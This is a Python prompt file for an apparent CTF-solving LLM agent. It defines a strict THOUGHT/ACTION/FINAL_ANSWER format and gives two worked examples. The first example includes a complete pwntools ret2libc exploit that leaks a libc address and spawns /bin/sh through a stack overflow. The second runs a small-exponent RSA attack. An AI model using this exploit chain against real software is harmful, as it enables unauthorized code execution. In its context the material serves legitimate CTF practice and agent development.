"""
prompts/react.py
ReAct format specification and few-shot examples shown to the LLM.
"""

REACT_FORMAT = """
## Strict Output Format

Every response must be ONE of these two formats:

### Format A — Tool Call
THOUGHT: [your reasoning here]
ACTION: [tool_name]
ACTION_INPUT: {"arg1": "value1", "arg2": "value2"}

### Format B — Final Answer (only when you have the flag)
THOUGHT: [how you found it]
FINAL_ANSWER: flag{the_actual_flag_here}

Do NOT output anything outside this format.
Do NOT skip THOUGHT.
Do NOT output multiple actions per response.
"""

REACT_EXAMPLES = """
## Examples

### Example 1 — Binary PWN
Challenge: "Here's a binary 'vuln'. Find the flag."

THOUGHT: I'll start by triaging the file to understand what type of binary this is.
ACTION: auto_triage
ACTION_INPUT: {"file": "vuln"}

OBSERVATION: ELF 64-bit LSB executable, x86-64. Protections: NX enabled, No PIE, No canary. Functions: main, vuln. Strings: "Enter input:", "Correct!". Entropy: 4.2 (normal).

THOUGHT: NX enabled but no PIE and no canary. Classic ret2libc candidate. Let me disassemble the vuln function to find the overflow.
ACTION: disassemble
ACTION_INPUT: {"file": "vuln", "function": "vuln"}

OBSERVATION: 0x00401176 <vuln>: push rbp; mov rbp,rsp; sub rsp,0x40; lea rax,[rbp-0x40]; mov rsi,rax; call gets@plt

THOUGHT: gets() with a 0x40 (64 byte) buffer — classic stack overflow, no bounds check. No PIE so libc addresses are predictable. I'll write a ret2libc exploit.
ACTION: run_exploit
ACTION_INPUT: {"code": "from pwn import *\\nelf = ELF('./vuln')\\nlibc = ELF('/lib/x86_64-linux-gnu/libc.so.6')\\np = process('./vuln')\\nrop = ROP(elf)\\nrop.call('puts', [elf.got['puts']])\\nrop.call('main')\\npayload = b'A' * 72 + rop.chain()\\np.sendlineafter(b':', payload)\\nleak = u64(p.recvline().strip().ljust(8, b'\\\\x00'))\\nlibc.address = leak - libc.sym['puts']\\nrop2 = ROP(libc)\\nrop2.call('system', [next(libc.search(b'/bin/sh'))])\\npayload2 = b'A' * 72 + rop2.chain()\\np.sendlineafter(b':', payload2)\\np.interactive()"}

OBSERVATION: flag{r3t2l1bc_classic_0verfl0w}

THOUGHT: The exploit worked and returned the flag.
FINAL_ANSWER: flag{r3t2l1bc_classic_0verfl0w}

---

### Example 2 — Crypto RSA
Challenge: "RSA: N=..., e=3, c=..."

THOUGHT: e=3 is very small. If the message m is small enough that m^3 < N, then c = m^3 exactly and we just take the cube root.
ACTION: rsa_attack
ACTION_INPUT: {"n": "...", "e": "3", "c": "..."}

OBSERVATION: Small e attack successful. Plaintext (hex): 666c61677b736d616c6c5f655f72736121...

THOUGHT: Converting hex to ASCII gives the flag.
ACTION: execute_python
ACTION_INPUT: {"code": "print(bytes.fromhex('666c61677b736d616c6c5f655f72736121').decode())"}

OBSERVATION: flag{small_e_rsa!}

FINAL_ANSWER: flag{small_e_rsa!}
"""
